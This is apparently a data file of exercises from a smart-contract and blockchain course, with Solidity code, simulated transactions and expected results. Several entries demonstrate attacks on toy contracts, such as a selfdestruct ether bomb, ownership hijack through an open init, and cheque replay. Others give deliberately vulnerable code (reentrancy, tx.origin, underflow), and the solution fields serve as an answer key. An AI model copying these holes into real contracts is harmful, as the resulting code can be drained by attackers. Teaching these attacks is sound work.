  "input": "Asha: deploy Cheque value 10\nMallory: Cheque.cash(Mallory, 2 ether, sign(Asha, Mallory, 2 ether))\nMallory: Cheque.cash(Mallory, 2 ether, sign(Asha, Mallory, 2 ether))\nMallory: Cheque.cash(Mallory, 9 ether, sign(Mallory, Mallory, 9 ether))\n",
  "out": "Asha: deploy Cheque value 10\n   ok, 357966 gas, Asha -10 ether, Cheque +10 ether\nMallory: Cheque.cash(Mallory, 2 ether, sign(Asha, Mallory, 2 ether))\n   ok, 37470 gas, Cheque -2 ether, Mallory +2 ether\nMallory: Cheque.cash(Mallory, 2 ether, sign(Asha, Mallory, 2 ether))\n   ok, 37470 gas, Cheque -2 ether, Mallory +2 ether\nMallory: Cheque.cash(Mallory, 9 ether, sign(Mallory, Mallory, 9 ether))\n   FAILED: Wrong signature\n"
 },
 {
  "id": "x-force",
  "group": "Attacks",
  "name": "Money that nobody asked for",
  "note": "The game counts on its exact balance. selfdestruct pushes one more ether in, and nobody can win.",
  "code": "contract Seven {\n    address public winner;\n\n    function put() public payable {\n        require(msg.value == 1 ether, \"1 ether\");\n        require(address(this).balance <= 7 ether, \"Full\");\n        if (address(this).balance == 7 ether) winner = msg.sender;\n    }\n}\n\ncontract Bomb {\n    constructor(address payable target) payable { selfdestruct(target); }\n}\n",
  "input": "Asha: deploy Seven\nBela: Seven.put() value 1\nMallory: deploy Bomb(Seven) value 6\nBela: Seven.put() value 1\nAsha: Seven.winner()\n",
  "out": "Asha: deploy Seven\n   ok, 209324 gas\nBela: Seven.put() value 1\n   ok, 21236 gas, Seven +1 ether, Bela -1 ether\nMallory: deploy Bomb(Seven) value 6\n   ok, 64296 gas, Seven +6 ether, Mallory -6 ether\nBela: Seven.put() value 1\n   FAILED: Full\nAsha: Seven.winner()\n   free, gives nobody (0)\n"
 },
 {
  "id": "x-open",
  "group": "Attacks",
  "name": "A door that was forgotten",
  "note": "init was meant for the constructor. Everybody can call it.",
  "code": "contract Vault {\n    address public owner;\n    function init() public payable { owner = msg.sender; }\n\n    function empty() public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Vault\nAsha: Vault.init() value 25\nMallory: Vault.empty()\nMallory: Vault.init()\nMallory: Vault.empty()\n",
  "out": "Asha: deploy Vault\n   ok, 228920 gas\nAsha: Vault.init() value 25\n   ok, 43347 gas, Asha -25 ether, Vault +25 ether\nMallory: Vault.empty()\n   FAILED: Not the owner\nMallory: Vault.init()\n   ok, 26247 gas\nMallory: Vault.empty()\n   ok, 30502 gas, Vault -25 ether, Mallory +25 ether\n"
 },
 {
  "id": "x-front",
  "group": "Attacks",
  "name": "Front-running, and how a commitment helps",
  "note": "Before a transaction is in a block, everybody can see it. First publish only the hash.",
  "code": "contract Riddle {\n    bytes32 answer; uint public prize;\n    mapping(address => bytes32) public committed;\n    mapping(address => uint) public when;\n\n    constructor(bytes32 a) payable { answer = a; prize = msg.value; }\n\n    function commit(bytes32 h) public { committed[msg.sender] = h; when[msg.sender] = block.number; }\n\n    function open(string memory text, uint secret) public {\n        require(block.number > when[msg.sender] && when[msg.sender] > 0, \"Commit first\");\n        require(committed[msg.sender] == keccak256(abi.encodePacked(text, secret, msg.sender)), \"This was not your commitment\");\n        require(keccak256(abi.encodePacked(text)) == answer, \"Wrong answer\");\n        uint x = prize;\n        prize = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Riddle(hash(\"echo\")) value 8\nBela: Riddle.commit(hash(\"echo\", 4711, Bela))\nMallory: Riddle.open(\"echo\", 4711)\nMallory: Riddle.commit(hash(\"echo\", 4711, Bela))\nMallory: Riddle.open(\"echo\", 4711)\nBela: Riddle.open(\"echo\", 4711)\n",
  "out": "Asha: deploy Riddle(hash(\"echo\")) value 8\n   ok, 649426 gas, Asha -8 ether, Riddle +8 ether\nBela: Riddle.commit(hash(\"echo\", 4711, Bela))\n   ok, 66444 gas\nMallory: Riddle.open(\"echo\", 4711)\n   FAILED: Commit first\nMallory: Riddle.commit(hash(\"echo\", 4711, Bela))\n   ok, 66444 gas\nMallory: Riddle.open(\"echo\", 4711)\n   FAILED: This was not your commitment\nBela: Riddle.open(\"echo\", 4711)\n   ok, 38070 gas, Riddle -8 ether, Bela +8 ether\n"
 },
 {
  "id": "a-add",
  "group": "Machine code",
  "name": "5 + 7",
  "note": "All values come from the stack, and the result goes back there.",
  "code": "PUSH 5\nPUSH 7\nADD\nPUSH 0\nMSTORE        // store the word at address 0\nPUSH 32\nPUSH 0\nRETURN        // give back 32 bytes from address 0\n",
  "input": "",
  "out": "Bytes: 0x60056007015f5260205ff3\nResult: 12\nGas for running: 22\n"
 },
 {
  "id": "a-loop",
  "group": "Machine code",
  "name": "Sum from 1 to 10",
  "note": "A loop with a label. The stack holds the sum and i.",
  "code": "      PUSH 0        // sum\n      PUSH 10       // i\nloop: DUP1          // sum i i\n      SWAP2         // i i sum\n      ADD           // i sum\n      SWAP1         // sum i\n      PUSH 1\n      SWAP1\n      SUB           // sum i-1\n      DUP1\n      JUMPI loop    // again if i is not 0\n      POP\n      PUSH 0\n      MSTORE\n      PUSH 32\n      PUSH 0\n      RETURN\n",
  "input": "",
  "out": "Bytes: 0x5f600a5b80910190600190038061000357505f5260205ff3\nResult: 55\nGas for running: 400\n"
 },
 {
  "id": "a-store",
  "group": "Machine code",
  "name": "Keep a number for ever",
  "note": "SSTORE is the most expensive ordinary instruction. The second one to the same place costs only 100.",
  "code": "PUSH 42\nPUSH 0\nSSTORE        // storage[0] = 42\nPUSH 43\nPUSH 0\nSSTORE        // the same place again\nPUSH 0\nSLOAD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "",
  "out": "Bytes: 0x602a5f55602b5f555f545f5260205ff3\nResult: 43\nGas for running: 22325\n"
 },
 {
  "id": "a-overflow",
  "group": "Machine code",
  "name": "The largest number plus one",
  "note": "256 bits are full. The EVM doesn't complain, the compiler has to test it.",
  "code": "PUSH 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff\nPUSH 1\nADD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "",
  "out": "Bytes: 0x7fffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff6001015f5260205ff3\nResult: 0\nGas for running: 22\n"
 },
 {
  "id": "a-gas",
  "group": "Machine code",
  "name": "A loop without an end",
  "note": "Turing completeness means that nobody can predict whether a program ends. Gas stops it anyway.",
  "code": "loop: JUMP loop\n",
  "input": "",
  "out": "Bytes: 0x5b61000056\nStops: out of gas\nGas for running: 179000\n"
 },
 {
  "id": "a-hash",
  "group": "Machine code",
  "name": "A hash",
  "note": "KECCAK256 reads from the memory. Its price depends on the length.",
  "code": "PUSH 0x414243\nPUSH 0\nMSTORE\nPUSH 3\nPUSH 29\nKECCAK256     // hash of the 3 bytes \"ABC\"\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "",
  "out": "Bytes: 0x624142435f526003601d205f5260205ff3\nResult: 101944615969939164969141577051226754539926052617117493190915597942149398983624\nGas for running: 63\n"
 },
 {
  "id": "a-owner",
  "group": "Machine code",
  "name": "Only one address may go on",
  "note": "CALLER is msg.sender. REVERT takes everything back.",
  "code": "CALLER\nPUSH 0        // storage 0 is empty, so nobody is the owner\nSLOAD\nEQ\nJUMPI good\nPUSH 0\nPUSH 0\nREVERT\ngood: STOP\n",
  "input": "",
  "out": "Bytes: 0x335f541461000b575f5ffd5b00\nStops: reverted\nGas for running: 2124\n"
 },
 {
  "id": "t-pay",
  "group": "Blocks and payments",
  "name": "Change comes back",
  "note": "Add a block in which Asha pays 12 to Bela and 8 to the shop. At the end the shop must have 8, Bela 62 and Asha 30.",
  "hint": "Begin with  block by Bela,  then one payment in each line. The reward of 50 goes to the miner.",
  "code": "difficulty 10\nblock by Asha\nblock by Bela\nAsha -> Bela 12\nAsha -> Shop 8\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    204\n  hash     000bcc1b53aaf8cd…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 000bcc1b53aaf8cd…\n  root     df33151f8bdc3e04…\n  nonce    1337\n  hash     0039236825197041…\n  0. reward for Bela\n  1. Asha → Bela 12\n  2. Asha → Shop 8\n  valid\n\nBalances: Bela 62, Shop 8, Asha 30\n"
 },
 {
  "id": "t-fee",
  "group": "Blocks and payments",
  "name": "Who gets the fee?",
  "note": "Chirag should mine the third block and end up with exactly 53. Nobody pays him directly.",
  "hint": "The fees of all payments in a block go to its miner, on top of the reward.",
  "code": "difficulty 10\nblock by Asha\nblock by Bela\nblock by Chirag\nAsha -> Shop 10 fee 1\nBela -> Shop 10 fee 2\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    204\n  hash     000bcc1b53aaf8cd…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 000bcc1b53aaf8cd…\n  root     43bd733fae2a3e9c…\n  nonce    4502\n  hash     001fd13507ac7775…\n  0. reward for Bela\n  valid\nBlock 3 by Chirag\n  previous 001fd13507ac7775…\n  root     4cfe74c8d0c5a666…\n  nonce    481\n  hash     000309e0b0949774…\n  0. reward for Chirag\n  1. Asha → Shop 10 (fee 1)\n  2. Bela → Shop 10 (fee 2)\n  valid\n\nBalances: Shop 20, Asha 39, Bela 38, Chirag 53\n"
 },
 {
  "id": "t-cert",
  "group": "Blocks and payments",
  "name": "A forged certificate",
  "note": "Be the cheater: in block 1 the note must say \"Mallory 9.9\", and all checks must be fine again. Leave the first four lines as they are.",
  "hint": "After the change the hash of block 1 is different. So block 2 no longer fits, and so on. How many blocks must be mined again?",
  "code": "difficulty 11\nblock by Asha\nnote \"Mallory 5.1\"\nblock by Bela\nblock by Chirag\nchange 1.1 to note \"Mallory 9.9\"\nmine again 1-3\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     9b678e05b3676fc5…\n  nonce    1923\n  hash     001639397e72f509…\n  0. reward for Asha\n  1. note \"Mallory 9.9\"\n  valid\nBlock 2 by Bela\n  previous 001639397e72f509…\n  root     43bd733fae2a3e9c…\n  nonce    552\n  hash     00065730cc387235…\n  0. reward for Bela\n  valid\nBlock 3 by Chirag\n  previous 00065730cc387235…\n  root     d1491345e8bc5cf5…\n  nonce    385\n  hash     000eb0c33b7c82ac…\n  0. reward for Chirag\n  valid\n\nBalances: Asha 50, Bela 50, Chirag 50\n"
 },
 {
  "id": "t-double",
  "group": "Blocks and payments",
  "name": "The rejected block",
  "note": "The network refuses this chain. Repair it by changing one line, so that the shop gets its 30 and Chirag his 15.",
  "hint": "Asha has two outputs, one from each of her blocks. \"again\" takes one that was already spent.",
  "code": "difficulty 10\nblock by Asha\nblock by Asha\nblock by Bela\nAsha -> Shop 30\nAsha -> Chirag 15\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    204\n  hash     000bcc1b53aaf8cd…\n  0. reward for Asha\n  valid\nBlock 2 by Asha\n  previous 000bcc1b53aaf8cd…\n  root     a2a3ff684590cdfd…\n  nonce    72\n  hash     000acb84a16115a9…\n  0. reward for Asha\n  valid\nBlock 3 by Bela\n  previous 000acb84a16115a9…\n  root     5c686863873a9799…\n  nonce    2863\n  hash     0010f4566c44c3a4…\n  0. reward for Bela\n  1. Asha → Shop 30\n  2. Asha → Chirag 15\n  valid\n\nBalances: Shop 30, Asha 55, Chirag 15, Bela 50\n"
 },
 {
  "id": "t-caught",
  "group": "Blocks and payments",
  "name": "Caught by the signature only",
  "note": "Change the payment in block 2 so that Mallory gets the 20. Do all the work again. At the end only one kind of check may fail: the signature. Leave the first five lines as they are.",
  "hint": "change 2.1 to …, and then mine again from block 2 to the end.",
  "code": "difficulty 10\nblock by Asha\nblock by Bela\nAsha -> Shop 20\nblock by Bela\nchange 2.1 to Asha -> Mallory 20\nmine again 2-3\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    204\n  hash     000bcc1b53aaf8cd…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 000bcc1b53aaf8cd…\n  root     b4560aff569d8049…\n  nonce    1337\n  hash     001ab4ec6b25704e…\n  0. reward for Bela\n  1. Asha → Mallory 20\n  REFUSED: The signature doesn't fit this payment. Something was changed after signing.\nBlock 3 by Bela\n  previous 001ab4ec6b25704e…\n  root     2e1711e9ac22b6b8…\n  nonce    495\n  hash     0023ef08df30d759…\n  0. reward for Bela\n  valid\n\nBalances: Asha 50, Bela 100\n"
 },
 {
  "id": "t-stale",
  "group": "Networks and attacks",
  "name": "Fewer lost blocks",
  "note": "The news needs 10 seconds. Choose the time between two blocks so that less than 5 % of the blocks are thrown away, but not more than 200 seconds. Change only that line.",
  "hint": "Lost share ≈ delay · (1 − 1/4) / block time.",
  "code": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 10\nblock every 190\nrun 20000\n",
  "input": "",
  "out": "Blocks in the common chain: 82\nThrown away: 1\nAsha: 25 % power, 13 blocks\nBela: 25 % power, 27 blocks\nChirag: 25 % power, 26 blocks\nDivya: 25 % power, 16 blocks\n"
 },
 {
  "id": "t-wait",
  "group": "Networks and attacks",
  "name": "A patient shop",
  "note": "Mallory has 20 % of the power. How many confirmations must the shop wait for, so that she succeeds with less than 1 %? Take the smallest number.",
  "hint": "Use the calculator for double spending, column \"Exact\".",
  "code": "kind pow\nAsha 50\nBela 30\nMallory 20\ndelay 1\nblock every 60\nrun 9000\ndouble spend by Mallory after 8\n",
  "input": "",
  "out": "Blocks in the common chain: 122\nThrown away: 1\nAsha: 50 % power, 73 blocks\nBela: 30 % power, 49 blocks\nMallory: 20 % power, 0 blocks\nThe double spend failed.\n"
 },
 {
  "id": "t-liars",
  "group": "Networks and attacks",
  "name": "Two liars",
  "note": "Mallory and Eve both lie. Add honest nodes, but as few as possible, so that the honest ones always agree and always finish.",
  "hint": "n ≥ 3f + 1.",
  "code": "kind pbft\nMallory lying\nEve lying\nBela\nChirag\nDivya\nFarid\nGita\nrequests 1\ndelay 2\nrun 2000\n",
  "input": "",
  "out": "Mallory (lying): -\nEve (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1\"\nDivya: request 1 decided as \"request 1\"\nFarid: request 1 decided as \"request 1\"\nGita: request 1 decided as \"request 1\"\nAll honest nodes agree.\nMessages: 92\n"
 },
 {
  "id": "t-break",
  "group": "Networks and attacks",
  "name": "Break the agreement",
  "note": "Four nodes stand one liar. Change as little as possible, so that two honest nodes decide for different things.",
  "hint": "One more liar is enough. The leader is the first node.",
  "code": "kind pbft\nMallory lying\nBela\nChirag\nDivya lying\nrequests 1\ndelay 2\nrun 2000\n",
  "input": "",
  "out": "Mallory (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1 (forged)\"\nDivya (lying): -\nHonest nodes disagree.\nMessages: 23\n"
 },
 {
  "id": "t-stop",
  "group": "Networks and attacks",
  "name": "Alive, but not final",
  "note": "All four hold 25 % of the stake. Let the chain grow, but no checkpoint may become final. Nobody lies, and the cable stays whole.",
  "hint": "More than two thirds of the stake must vote. Somebody could be offline.",
  "code": "kind pos\nAsha 25\nBela 25\nChirag 25 offline\nDivya 25 offline\nslot 12\nrun 600\n",
  "input": "",
  "out": "Blocks in the common chain: 26\nThrown away: 0\nAsha: 25 % stake, 16 blocks\nBela: 25 % stake, 10 blocks\nChirag: 25 % stake, 0 blocks\nDivya: 25 % stake, 0 blocks\nFinal up to block 0 of 26\n"
 },
 {
  "id": "t-selfish",
  "group": "Networks and attacks",
  "name": "From when does it pay?",
  "note": "Give Mallory a whole number of percent, as small as possible, so that selfish mining brings her more than her share. The four others share the rest, and nobody hears her blocks first.",
  "hint": "The limit is (1 − γ) / (3 − 2γ) with γ = 0.",
  "code": "kind pow\nAsha\nBela\nChirag\nDivya\nMallory 34 selfish\ndelay 0.01\nblock every 60\nrun 12000\n",
  "input": "",
  "out": "Blocks in the common chain: 172\nThrown away: 47\nAsha: 17 % power, 37 blocks\nBela: 17 % power, 25 blocks\nChirag: 17 % power, 37 blocks\nDivya: 17 % power, 24 blocks\nMallory: 34 % power, 49 blocks\n"
 },
 {
  "id": "f-reenter",
  "group": "Find the mistake",
  "name": "The bank that pays twice",
  "note": "The thief empties this bank. Change the order of the lines in withdraw, so that everybody gets only their own money.",
  "hint": "First set the balance to 0, then send.",
  "code": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        balance[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Bank\nBela: Bank.deposit() value 5\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1\nBela: Bank.withdraw()",
  "out": "Asha: deploy Bank\n   ok, 286801 gas\nBela: Bank.deposit() value 5\n   ok, 43579 gas, Bank +5 ether, Bela -5 ether\nMallory: deploy Thief(Bank)\n   ok, 199499 gas\nMallory: Thief.attack() value 1\n   FAILED: The call was taken back without a reason.\nBela: Bank.withdraw()\n   ok, 28707 gas, Bank -5 ether, Bela +5 ether\n",
  "start": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n        balance[msg.sender] = 0;\n    }\n}\n"
 },
 {
  "id": "f-origin",
  "group": "Find the mistake",
  "name": "The wrong question",
  "note": "The game can empty the wallet of Asha as soon as she plays. One word in pay is wrong.",
  "hint": "tx.origin is the person at the very beginning. Who calls directly?",
  "code": "contract Wallet {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function pay(address payable to, uint value) public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Wallet value 10\nMallory: deploy Game(Wallet)\nAsha: Game.play()",
  "out": "Asha: deploy Wallet value 10\n   ok, 244194 gas, Asha -10 ether, Wallet +10 ether\nMallory: deploy Game(Wallet)\n   ok, 203168 gas\nAsha: Game.play()\n   FAILED: Not the owner\n",
  "start": "contract Wallet {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function pay(address payable to, uint value) public {\n        require(tx.origin == owner, \"Not the owner\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n"
 },
 {
  "id": "f-owner",
  "group": "Find the mistake",
  "name": "Anybody can take the money",
  "note": "Only the one who deployed the box may open it. Everybody may put something in.",
  "hint": "Remember msg.sender in the constructor and compare it with require.",
  "code": "contract Box {\n    address owner;\n    constructor() { owner = msg.sender; }\n\n    function put() public payable { }\n\n    function open() public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Box\nBela: Box.put() value 4\nMallory: Box.open()\nAsha: Box.open()",
  "out": "Asha: deploy Box\n   ok, 200239 gas\nBela: Box.put() value 4\n   ok, 21161 gas, Box +4 ether, Bela -4 ether\nMallory: Box.open()\n   FAILED: Not the owner\nAsha: Box.open()\n   ok, 30480 gas, Asha +4 ether, Box -4 ether\n",
  "start": "contract Box {\n    function put() public payable { }\n\n    function open() public {\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n"
 },
 {
  "id": "f-vote",
  "group": "Find the mistake",
  "name": "Vote as often as you like",
  "note": "Everybody may vote once. Now one person can decide the whole election.",
  "hint": "A mapping(address => bool) remembers who has voted.",
  "code": "contract Vote {\n    uint[3] public votes;\n    mapping(address => bool) done;\n\n    function vote(uint i) public {\n        require(!done[msg.sender], \"Only once\");\n        done[msg.sender] = true;\n        votes[i]++;\n    }\n}\n",
  "input": "Asha: deploy Vote\nAsha: Vote.vote(1)\nMallory: Vote.vote(2)\nMallory: Vote.vote(2)\nBela: Vote.vote(1)\nBela: Vote.votes(1)\nBela: Vote.votes(2)",
  "out": "Asha: deploy Vote\n   ok, 245772 gas\nAsha: Vote.vote(1)\n   ok, 66360 gas\nMallory: Vote.vote(2)\n   ok, 66360 gas\nMallory: Vote.vote(2)\n   FAILED: Only once\nBela: Vote.vote(1)\n   ok, 49260 gas\nBela: Vote.votes(1)\n   free, gives 2\nBela: Vote.votes(2)\n   free, gives 1\n",
  "start": "contract Vote {\n    uint[3] public votes;\n\n    function vote(uint i) public {\n        votes[i]++;\n    }\n}\n"
 },
 {
  "id": "f-overflow",
  "group": "Find the mistake",
  "name": "Rich by subtraction",
  "note": "Mallory owns nothing and can still send. Repair the condition. The unchecked block may stay or go.",
  "hint": "balance − value ≥ 0 is always true for uint. Compare the two numbers directly.",
  "code": "contract Token {\n    mapping(address => uint) public balanceOf;\n    constructor() { balanceOf[msg.sender] = 1000; }\n\n    function transfer(address to, uint value) public {\n        require(balanceOf[msg.sender] >= value, \"Not enough\");\n        balanceOf[msg.sender] -= value;\n        balanceOf[to] += value;\n    }\n}\n",
  "input": "Asha: deploy Token\nAsha: Token.transfer(Bela, 300)\nMallory: Token.transfer(Bela, 1)\nBela: Token.transfer(Asha, 301)\nBela: Token.transfer(Asha, 300)\nAsha: Token.balanceOf(Asha)\nAsha: Token.balanceOf(Mallory)",
  "out": "Asha: deploy Token\n   ok, 304461 gas\nAsha: Token.transfer(Bela, 300)\n   ok, 50110 gas\nMallory: Token.transfer(Bela, 1)\n   FAILED: Not enough\nBela: Token.transfer(Asha, 301)\n   FAILED: Not enough\nBela: Token.transfer(Asha, 300)\n   ok, 28210 gas\nAsha: Token.balanceOf(Asha)\n   free, gives 1000\nAsha: Token.balanceOf(Mallory)\n   free, gives 0\n",
  "start": "contract Token {\n    mapping(address => uint) public balanceOf;\n    constructor() { balanceOf[msg.sender] = 1000; }\n\n    function transfer(address to, uint value) public {\n        unchecked {\n            require(balanceOf[msg.sender] - value >= 0, \"Not enough\");\n            balanceOf[msg.sender] -= value;\n            balanceOf[to] += value;\n        }\n    }\n}\n"
 },
 {
  "id": "f-replay",
  "group": "Find the mistake",
  "name": "A cheque works only once",
  "note": "A signed cheque can be cashed again and again. Make every cheque usable only once.",
  "hint": "Remember the hash of each cheque that was paid: mapping(bytes32 => bool).",
  "code": "contract Cheque {\n    address owner = msg.sender;\n    mapping(bytes32 => bool) used;\n    constructor() payable { }\n\n    function cash(address payable to, uint value, uint number, uint8 v, bytes32 r, bytes32 s) public {\n        bytes32 h = keccak256(abi.encodePacked(to, value, number));\n        require(!used[h], \"Already paid\");\n        require(ecrecover(h, v, r, s) == owner, \"Wrong signature\");\n        used[h] = true;\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Cheque value 10\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\nBela: Cheque.cash(Bela, 2 ether, 2, sign(Asha, Bela, 2 ether, 2))\nMallory: Cheque.cash(Mallory, 2 ether, 3, sign(Mallory, Mallory, 2 ether, 3))",
  "out": "Asha: deploy Cheque value 10\n   ok, 417053 gas, Asha -10 ether, Cheque +10 ether\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\n   ok, 60408 gas, Cheque -2 ether, Bela +2 ether\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\n   FAILED: Already paid\nBela: Cheque.cash(Bela, 2 ether, 2, sign(Asha, Bela, 2 ether, 2))\n   ok, 60408 gas, Cheque -2 ether, Bela +2 ether\nMallory: Cheque.cash(Mallory, 2 ether, 3, sign(Mallory, Mallory, 2 ether, 3))\n   FAILED: Wrong signature\n",
  "start": "contract Cheque {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function cash(address payable to, uint value, uint number, uint8 v, bytes32 r, bytes32 s) public {\n        bytes32 h = keccak256(abi.encodePacked(to, value, number));\n        require(ecrecover(h, v, r, s) == owner, \"Wrong signature\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n"
 },
 {
  "id": "f-gas",
  "group": "Find the mistake",
  "name": "Too expensive",
  "note": "sum(n) adds 1 + 2 + … + n to total. For n = 50 it may cost at most 40,000 gas (without the first use). The result must stay the same.",
  "hint": "Writing into the storage is expensive. Do it once.",
  "code": "contract Adder {\n    uint public total = 1;\n\n    function sum(uint n) public {\n        total += n * (n + 1) / 2;\n    }\n}\n",
  "input": "Asha: deploy Adder\nAsha: Adder.sum(50)\nAsha: Adder.sum(0)\nAsha: Adder.sum(7)\nAsha: Adder.total()",
  "out": "Asha: deploy Adder\n   ok, 209940 gas\nAsha: Adder.sum(50)\n   ok, 27404 gas\nAsha: Adder.sum(0)\n   ok, 24592 gas\nAsha: Adder.sum(7)\n   ok, 27404 gas\nAsha: Adder.total()\n   free, gives 1304\n",
  "start": "contract Adder {\n    uint public total = 1;\n\n    function sum(uint n) public {\n        for (uint i = 1; i <= n; i++) total += i;\n    }\n}\n"
 },
 {
  "id": "w-register",
  "group": "Write a contract",
  "name": "Marks that only the teacher can enter",
  "note": "Write set(address student, uint marks) for the one who deployed the contract only, with at most 100 marks. The mapping marks is public.",
  "hint": "Two require lines and one assignment.",
  "code": "contract Marks {\n    mapping(address => uint) public marks;\n    address teacher = msg.sender;\n\n    function set(address student, uint m) public {\n        require(msg.sender == teacher, \"Only the teacher\");\n        require(m <= 100, \"At most 100\");\n        marks[student] = m;\n    }\n}\n",
  "input": "Asha: deploy Marks\nAsha: Marks.set(Bela, 72)\nBela: Marks.set(Bela, 99)\nAsha: Marks.set(Chirag, 101)\nBela: Marks.marks(Bela)\nBela: Marks.marks(Chirag)",
  "out": "Asha: deploy Marks\n   ok, 291630 gas\nAsha: Marks.set(Bela, 72)\n   ok, 46587 gas\nBela: Marks.set(Bela, 99)\n   FAILED: Only the teacher\nAsha: Marks.set(Chirag, 101)\n   FAILED: At most 100\nBela: Marks.marks(Bela)\n   free, gives 72\nBela: Marks.marks(Chirag)\n   free, gives 0\n"
 },
 {
  "id": "w-token",
  "group": "Write a contract",
  "name": "Your own token",
  "note": "Write transfer. It fails if the sender has too little. Otherwise the amount goes from one to the other, and the event Transfer is sent.",
  "hint": "Since version 0.8 the subtraction fails by itself, but require with a text is friendlier.",
  "code": "contract Token {\n    mapping(address => uint) public balanceOf;\n    event Transfer(address indexed from, address indexed to, uint value);\n\n    constructor(uint n) { balanceOf[msg.sender] = n; }\n\n    function transfer(address to, uint value) public returns (bool) {\n        require(balanceOf[msg.sender] >= value, \"Not enough\");\n        balanceOf[msg.sender] -= value;\n        balanceOf[to] += value;\n        emit Transfer(msg.sender, to, value);\n        return true;\n    }\n}\n",
  "input": "Asha: deploy Token(5)\nAsha: Token.transfer(Asha, 5)\nAsha: Token.balanceOf(Asha)",
  "out": "Asha: deploy Token(5)\n   ok, 345570 gas\nAsha: Token.transfer(Asha, 5)\n   ok, 27545 gas, gives true\nAsha: Token.balanceOf(Asha)\n   free, gives 5\n"
 },
 {
  "id": "w-lock",
  "group": "Write a contract",
  "name": "Money for later",
  "note": "put() keeps the money of the sender. take() gives it back, but not before one hour has passed since the last put().",
  "hint": "block.timestamp + 1 hours. Set the amount to 0 before you send.",
  "code": "contract Later {\n    mapping(address => uint) public amount;\n    mapping(address => uint) free;\n\n    function put() public payable {\n        amount[msg.sender] += msg.value;\n        free[msg.sender] = block.timestamp + 1 hours;\n    }\n\n    function take() public {\n        require(block.timestamp >= free[msg.sender], \"Too early\");\n        uint x = amount[msg.sender];\n        amount[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Later\nBela: Later.put() value 3\ntime +50 minutes\nBela: Later.put() value 1\ntime +20 minutes\nBela: Later.take()\nChirag: Later.put() value 2\ntime +2 hours\nBela: Later.take()",
  "out": "Asha: deploy Later\n   ok, 317261 gas\nBela: Later.put() value 3\n   ok, 65964 gas, Later +3 ether, Bela -3 ether\ntime +50 minutes\nBela: Later.put() value 1\n   ok, 31764 gas, Later +1 ether, Bela -1 ether\ntime +20 minutes\nBela: Later.take()\n   FAILED: Too early\nChirag: Later.put() value 2\n   ok, 65964 gas, Later +2 ether, Chirag -2 ether\ntime +2 hours\nBela: Later.take()\n   ok, 30897 gas, Later -4 ether, Bela +4 ether\n"
 },
 {
  "id": "w-king",
  "group": "Write a contract",
  "name": "The old king fetches his money",
  "note": "A stubborn king can block this game. Do not send in claim. Write the amount into owed instead, and let everybody fetch it with withdraw().",
  "hint": "owed[king] += price; and in withdraw the usual three steps.",
  "code": "contract King {\n    address public king; uint public price;\n    mapping(address => uint) public owed;\n\n    function claim() public payable {\n        require(msg.value > price, \"Too low\");\n        if (king != address(0)) owed[king] += price;\n        king = msg.sender;\n        price = msg.value;\n    }\n\n    function withdraw() public {\n        uint x = owed[msg.sender];\n        owed[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
